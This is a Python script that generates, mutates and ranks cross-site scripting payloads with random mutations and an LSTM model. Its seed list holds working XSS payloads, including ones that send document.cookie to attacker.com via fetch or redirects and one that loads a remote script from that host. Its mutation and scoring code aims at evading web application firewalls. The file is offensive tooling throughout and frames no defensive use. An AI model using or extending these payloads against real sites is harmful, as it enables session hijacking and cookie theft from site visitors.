# ml_payload_generator.py - Generate XSS payloads using ML
import numpy as np
import tensorflow as tf
from tensorflow.keras import layers, models
import random
import json
import re
from sklearn.model_selection import train_test_split
from sklearn.feature_extraction.text import TfidfVectorizer

class XSSPayloadGenerator:
    def __init__(self):
        self.model = None
        self.tokenizer = None
        self.vectorizer = TfidfVectorizer(analyzer='char', ngram_range=(2, 6))
        self.payloads = self._load_seed_payloads()
        
    def _load_seed_payloads(self):
        """Load seed payloads for training"""
        return [
            # Basic XSS
            '<script>alert(1)</script>',
            '<img src=x onerror=alert(1)>',
            '<svg/onload=alert(1)>',
            '<body onload=alert(1)>',
            
            # Obfuscated
            '<ScRiPt>alert(1)</ScRiPt>',
            '<img/src=x/onerror=alert(1)>',
            '<svg/onload=alert`1`>',
            
            # Encoded
            '%3Cscript%3Ealert(1)%3C/script%3E',
            '&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;',
            
            # WAF bypass
            '<script/src=//attacker.com/xss.js>',
            '"><script>alert(1)</script>',
            '};alert(1);//',
            
            # Context-specific
            '";alert(1);//',
            '\'-alert(1)-\'',
            '}</script><script>alert(1)',
            
            # Advanced
            '<img src="x" onerror="fetch(\'//attacker.com/?\'+document.cookie)">',
            '<svg onload="window.location=\'//attacker.com/?\'+document.cookie">',
            '<input onfocus="alert(1)" autofocus>',
            
            # DOM-based
            'javascript:alert(1)',
            'data:text/html,<script>alert(1)</script>',
            'vbscript:alert(1)',
            
            # Event handlers
            '<div onmouseover=alert(1)>x</div>',
            '<form onsubmit=alert(1)>x</form>',
            '<iframe onload=alert(1)>',
            
            # Mixed
            '<img src="x" onerror="eval(atob(\'YWxlcnQoMSk=\'))">',
            '<svg/onload=fetch("//attacker.com/"+document.cookie)>',
            '<script>document.location="//attacker.com/"+document.cookie</script>'
        ]
    
    def generate_variants(self, payload, count=10):
        """Generate variants of a payload using mutations"""
        variants = []
        
        for _ in range(count):
            variant = self._mutate_payload(payload)
            if variant and variant not in variants:
                variants.append(variant)
        
        return variants
    
    def _mutate_payload(self, payload):
        """Mutate payload using various techniques"""
        mutations = [
            self._case_mutate,
            self._space_mutate,
            self._comment_mutate,
            self._encode_mutate,
            self._reorder_mutate,
            self._substitute_mutate
        ]
        
        # Apply random mutations
        for _ in range(random.randint(1, 3)):
            mutation = random.choice(mutations)
            payload = mutation(payload)
        
        return payload
    
    def _case_mutate(self, payload):
        """Random case mutation"""
        result = []
        for char in payload:
            if char.isalpha() and random.random() < 0.3:
                result.append(char.upper() if random.random() < 0.5 else char.lower())
            else:
                result.append(char)
        return ''.join(result)
    
    def _space_mutate(self, payload):
        """Add random spaces"""
        parts = []
        for char in payload:
            parts.append(char)
            if random.random() < 0.1 and char in '<>=':
                parts.append(' ' * random.randint(1, 3))
        return ''.join(parts)
    
    def _comment_mutate(self, payload):
        """Insert comments"""
        if '<' in payload and '>' in payload:
            parts = payload.split('>')
            if len(parts) >= 2:
                parts[0] = parts[0] + '<!--' + 'x' * random.randint(1, 5) + '-->'
                return '>'.join(parts)
        return payload
    
    def _encode_mutate(self, payload):
        """Partial encoding"""
        chars = []
        for char in payload:
            if random.random() < 0.2:
                chars.append(f'&#x{ord(char):x};')
            elif random.random() < 0.2:
                chars.append(f'%{ord(char):02x}')
            else:
                chars.append(char)
        return ''.join(chars)
    
    def _reorder_mutate(self, payload):
        """Reorder attributes"""
        if '<' in payload and '>' in payload:
            tag = payload.split('>')[0] + '>'
            attr_match = re.search(r'(\w+)=["\']([^"\']*)["\']', payload)
            if attr_match:
                attrs = re.findall(r'(\w+)=["\']([^"\']*)["\']', payload)
                if len(attrs) > 1:
                    random.shuffle(attrs)
                    new_payload = f'<{tag.split()[0]}'
                    for name, value in attrs:
                        new_payload += f' {name}="{value}"'
                    new_payload += '>'
                    return new_payload
        return payload
    
    def _substitute_mutate(self, payload):
        """Substitute characters"""
        substitutions = {
            'alert': ['alert', 'prompt', 'confirm', 'eval', 'fetch'],
            'onload': ['onload', 'onerror', 'onclick', 'onmouseover', 'onfocus'],
            '<': ['<', '&#x3C;', '%3C', '\\u003C'],
            '>': ['>', '&#x3E;', '%3E', '\\u003E'],
            '"': ['"', "'", '&#x22;', '%22'],
            "'": ["'", '"', '&#x27;', '%27']
        }
        
        for pattern, replacements in substitutions.items():
            if pattern in payload:
                payload = payload.replace(pattern, random.choice(replacements))
        
        return payload
    
    def train_model(self, epochs=50):
        """Train a neural network on XSS payloads"""
        print('[ML] Training XSS payload generator...')
        
        # Prepare data
        data = self.payloads
        data += self._generate_synthetic_data(data, 1000)
        
        # Character-level encoding
        chars = sorted(list(set(''.join(data))))
        char_to_idx = {c: i for i, c in enumerate(chars)}
        idx_to_char = {i: c for c, i in char_to_idx.items()}
        
        # Prepare sequences
        seq_length = 50
        X, y = [], []
        
        for text in data:
            for i in range(len(text) - seq_length):
                seq_in = text[i:i+seq_length]
                seq_out = text[i+seq_length]
                X.append([char_to_idx[char] for char in seq_in])
                y.append(char_to_idx[seq_out])
        
        X = np.array(X)
        y = np.array(y)
        
        # Build model
        model = models.Sequential([
            layers.Embedding(len(chars), 50, input_length=seq_length),
            layers.LSTM(128, return_sequences=True),
            layers.LSTM(128),
            layers.Dense(len(chars), activation='softmax')
        ])
        
        model.compile(optimizer='adam', 
                     loss='sparse_categorical_crossentropy',
                     metrics=['accuracy'])
        
        model.fit(X, y, epochs=epochs, batch_size=32, verbose=1)
        
        self.model = model
        self.char_to_idx = char_to_idx
        self.idx_to_char = idx_to_char
        self.seq_length = seq_length
        
        print('[ML] Model training complete')
        return model
    
    def _generate_synthetic_data(self, seed_data, count):
        """Generate synthetic data from seed"""
        synthetic = []
        
        for _ in range(count):
            base = random.choice(seed_data)
            variant = self._mutate_payload(base)
            synthetic.append(variant)
        
        return synthetic
    
    def generate_payload(self, seed=None):
        """Generate a new XSS payload using the trained model"""
        if not self.model:
            print('[ML] Model not trained, using random mutation')
            return self._mutate_payload(random.choice(self.payloads))
        
        # Generate using model
        start_text = seed or random.choice(self.payloads)[:self.seq_length]
        
        generated = start_text
        for _ in range(random.randint(10, 50)):
            x = np.array([[self.char_to_idx.get(c, 0) for c in generated[-self.seq_length:]]])
            pred = self.model.predict(x, verbose=0)[0]
            next_char = self.idx_to_char[np.argmax(pred)]
            generated += next_char
            
            # Stop if we have a complete tag
            if generated.endswith('>') or generated.endswith('//'):
                break
        
        return generated
    
    def generate_batch(self, count=100):
        """Generate a batch of payloads"""
        payloads = []
        
        # Use different techniques
        for _ in range(count):
            if random.random() < 0.5 and self.model:
                payload = self.generate_payload()
            else:
                payload = self._mutate_payload(random.choice(self.payloads))
            
            if payload and len(payload) > 5 and len(payload) < 200:
                payloads.append(payload)
        
        return payloads
    
    def evaluate_payload(self, payload):
        """Evaluate payload effectiveness"""
        score = 0
        
        # Length score (shorter is better)
        if len(payload) < 100:
            score += 10
        
        # Obfuscation score
        if '%' in payload:
            score += 5
        if '&#' in payload:
            score += 5
        if '\\u' in payload:
            score += 5
        
        # WAF bypass indicators
        if '/*' in payload or '-->' in payload:
            score += 10
        
        # Event handler presence
        if re.search(r'on\w+=', payload):
            score += 10
        
        # JavaScript execution
        if re.search(r'alert|eval|fetch|window\.location', payload):
            score += 20
        
        return score

# Usage
ml_gen = XSSPayloadGenerator()

# Train model
ml_gen.train_model(epochs=20)

# Generate payloads
payloads = ml_gen.generate_batch(50)

# Evaluate and sort
payloads.sort(key=lambda p: ml_gen.evaluate_payload(p), reverse=True)

# Print top 10
print('[ML] Top 10 generated payloads:')
for i, payload in enumerate(payloads[:10], 1):
    score = ml_gen.evaluate_payload(payload)
    print(f'{i}. {payload} (score: {score})')

# Save payloads
with open('ml_payloads.txt', 'w') as f:
    for payload in payloads:
        f.write(payload + '\n')
